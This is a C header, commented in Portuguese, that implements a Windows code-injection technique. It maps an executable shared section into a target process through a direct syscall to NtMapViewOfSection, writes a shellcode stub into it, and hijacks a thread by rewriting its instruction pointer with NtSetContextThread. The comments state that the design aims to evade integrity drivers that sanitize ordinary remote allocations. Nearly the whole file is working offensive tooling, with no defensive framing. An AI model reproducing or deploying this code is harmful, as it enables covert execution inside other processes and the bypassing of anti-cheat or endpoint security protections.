// injector_apc_smem_v120.h — v1.20: stub em MEMORIA COMPARTILHADA (section) mapeada no alvo via
// NtMapViewOfSection, em vez de VirtualAllocEx (heap "estranho" que o driver sanitiza).
//
// Racional do pedido: drivers de integridade costumam aceitar RIP em memoria mapeada de SECOES legitimas
// (padrao de profilers/debuggers). Aqui: CreateFileMapping (nome Global\hv1_bridge_stubs) no injetor ->
// NtMapViewOfSection com o handle do alvo (mesmo objeto de kernel) num endereco fixo -> WriteProcessMemory
// do stub -> ghost poke (NtSetContextThread via syscall) apontando o RIP para essa view.
#ifndef HV_INJECTOR_APC_SMEM_V120_H
#define HV_INJECTOR_APC_SMEM_V120_H

typedef NTSTATUS(NTAPI* pNtMapViewOfSection)(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T, void*, SIZE_T*,
                                             int, unsigned long, unsigned long);

struct SmemStub {
    HANDLE mapping;          // CreateFileMapping local
    void*  local_view;       // view no injetor (onde o stub e' escrito)
    unsigned long long remote_view;   // view no alvo (o RIP aponta aqui)
    unsigned long long size;
    int ok;
};

// Cria a secao, mapeia no alvo (NtMapViewOfSection) e escreve o stub nos DOIS lados.
static int smem_prepare(SmemStub* s, HANDLE hp, SysStubs* sy, unsigned long long preferred_base,
                        unsigned long long nt_test_alert, unsigned long long rip0, unsigned long long* out_base) {
    memset(s, 0, sizeof(*s));
    const SIZE_T SZ = 0x2000;
    char name[96];
    _snprintf_s(name, sizeof(name), _TRUNCATE, "Global\\hv1_bridge_stubs_%lu", (unsigned long)GetCurrentProcessId());
    s->mapping = CreateFileMappingA(INVALID_HANDLE_VALUE, NULL, PAGE_EXECUTE_READWRITE, 0, (DWORD)SZ, name);
    if (!s->mapping) { printf("SMEM_FAIL: CreateFileMapping err=%lu\n", GetLastError()); return 0; }
    s->local_view = MapViewOfFile(s->mapping, FILE_MAP_ALL_ACCESS | FILE_MAP_EXECUTE, 0, 0, SZ);
    if (!s->local_view) { printf("SMEM_FAIL: MapViewOfFile(local) err=%lu\n", GetLastError()); CloseHandle(s->mapping); return 0; }

    // syscall NtMapViewOfSection resolvido por SSN (mesma tecnica do ghost poke)
    HMODULE nt = GetModuleHandleA("ntdll.dll");
    PVOID fn = nt ? (PVOID)GetProcAddress(nt, "NtMapViewOfSection") : NULL;
    unsigned long ssn = 0;
    if (!fn || !resolve_ssn(fn, &ssn)) { printf("SMEM_FAIL: NtMapViewOfSection nao resolvido\n"); UnmapViewOfFile(s->local_view); CloseHandle(s->mapping); return 0; }
    pNtMapViewOfSection mapsec = (pNtMapViewOfSection)make_sys_stub(ssn);
    printf("SMEM: NtMapViewOfSection ssn=0x%lX stub=%p secao=%s\n", ssn, (void*)mapsec, name);

    void* base = (void*)(uintptr_t)preferred_base;
    SIZE_T view = SZ;
    NTSTATUS st = mapsec(s->mapping, hp, &base, 0, SZ, NULL, &view, 2 /*ViewShare*/, 0, PAGE_EXECUTE_READWRITE);
    printf("SMEM: NtMapViewOfSection NTSTATUS=0x%08lX base=%p view=0x%llX (pedido 0x%llX)\n",
           (unsigned long)st, base, (unsigned long long)view, preferred_base);
    if (st < 0) { UnmapViewOfFile(s->local_view); CloseHandle(s->mapping); return 0; }
    s->remote_view = (unsigned long long)(uintptr_t)base;
    s->size = view;
    if (out_base) *out_base = s->remote_view;

    // stub: mov rax,<NtTestAlert>; call rax; mov rax,<rip0>; jmp rax   (24 B)
    unsigned char code[24];
    code[0] = 0x48; code[1] = 0xB8; memcpy(code + 2, &nt_test_alert, 8);
    code[10] = 0xFF; code[11] = 0xD0;
    code[12] = 0x48; code[13] = 0xB8; memcpy(code + 14, &rip0, 8);
    code[22] = 0xFF; code[23] = 0xE0;
    memcpy(s->local_view, code, sizeof(code));                       // lado local
    if (!WriteProcessMemory(hp, (void*)(uintptr_t)s->remote_view, code, sizeof(code), NULL)) {
        printf("SMEM_FAIL: WriteProcessMemory(view remota) err=%lu\n", GetLastError());
        UnmapViewOfFile(s->local_view); CloseHandle(s->mapping); return 0;
    }
    s->ok = 1;
    printf("SMEM: stub escrito em local=%p remoto=0x%llX (secao %s)\n", s->local_view, s->remote_view, name);
    return 1;
}

static void smem_release(SmemStub* s) {
    if (s->local_view) UnmapViewOfFile(s->local_view);
    if (s->mapping) CloseHandle(s->mapping);
    s->ok = 0;
}

// GHOST POKE com RIP na view MAPEADA (nao em VirtualAllocEx)
static int ghost_poke_smem(HANDLE hp, DWORD tid, unsigned long long stub_va, SysStubs* sy) {
    if (!sy || !sy->ok) { printf("SMEM_FAIL: stubs de syscall indisponiveis\n"); return 0; }
    HANDLE ht = OpenThread(THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_QUERY_INFORMATION, FALSE, tid);
    if (!ht) { printf("SMEM_FAIL: OpenThread err=%lu\n", GetLastError()); return 0; }
    unsigned long prev = 0;
    NTSTATUS st = sy->suspend(ht, &prev);
    if (st < 0) { printf("SMEM_FAIL: NtSuspendThread 0x%08lX\n", (unsigned long)st); CloseHandle(ht); return 0; }
    CONTEXT ctx; memset(&ctx, 0, sizeof(ctx)); ctx.ContextFlags = CONTEXT_CONTROL;
    if (sy->getctx(ht, &ctx) < 0) { printf("SMEM_FAIL: NtGetContextThread\n"); sy->resume(ht, NULL); CloseHandle(ht); return 0; }
    unsigned long long rip0 = (unsigned long long)ctx.Rip;
    // v1.20b: reescreve o stub com o RIP ATUAL (o scan pode ter rodado antes; o "retorno" tem de ser o
    // endereco vivo, senao a thread salta para um endereco velho ao terminar o NtTestAlert).
    {
        HMODULE nt = GetModuleHandleA("ntdll.dll");
        unsigned long long ta = 0;
        // NtTestAlert do ALVO: usa a mesma base de ntdll do alvo quando disponivel
        unsigned long long nt_target = 0;
        HANDLE ms = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, GetProcessId(hp));
        if (ms != INVALID_HANDLE_VALUE) {
            MODULEENTRY32 me; me.dwSize = sizeof(me);
            if (Module32First(ms, &me)) {
                do { if (!_stricmp(me.szModule, "ntdll.dll")) { nt_target = (unsigned long long)(uintptr_t)me.modBaseAddr; break; } } while (Module32Next(ms, &me));
            }
            CloseHandle(ms);
        }
        if (nt && nt_target) {
            unsigned long long rva = (unsigned long long)(uintptr_t)GetProcAddress(nt, "NtTestAlert") - (unsigned long long)(uintptr_t)nt;
            ta = nt_target + rva;
        }
        if (ta) {
            unsigned char code[24];
            code[0] = 0x48; code[1] = 0xB8; memcpy(code + 2, &ta, 8);
            code[10] = 0xFF; code[11] = 0xD0;
            code[12] = 0x48; code[13] = 0xB8; memcpy(code + 14, &rip0, 8);
            code[22] = 0xFF; code[23] = 0xE0;
            WriteProcessMemory(hp, (void*)(uintptr_t)stub_va, code, sizeof(code), NULL);
        }
    }
    CONTEXT nc; memset(&nc, 0, sizeof(nc)); nc.ContextFlags = CONTEXT_CONTROL;
    nc.Rip = (DWORD64)stub_va;
    st = sy->setctx(ht, &nc);
    printf("SMEM: NtSetContextThread NTSTATUS=0x%08lX (RIP->0x%llX, era 0x%llX)\n",
           (unsigned long)st, stub_va, rip0);
    CONTEXT chk; memset(&chk, 0, sizeof(chk)); chk.ContextFlags = CONTEXT_CONTROL;
    st = sy->getctx(ht, &chk);
    int good = (st >= 0) && ((unsigned long long)chk.Rip >= stub_va && (unsigned long long)chk.Rip < stub_va + 0x2000);
    if (st >= 0)
        printf("SMEM readback: rip=0x%llX %s (stub mapeado=0x%llX)\n", (unsigned long long)chk.Rip,
               good ? "== STUB EM SECAO (contexto aceito)" : "(fora da secao: sanitizado ou ja executou)", stub_va);
    if (!good) { nc.Rip = (DWORD64)rip0; sy->setctx(ht, &nc); }
    unsigned long prev2 = 0;
    sy->resume(ht, &prev2);
    CloseHandle(ht);
    return good;
}

#endif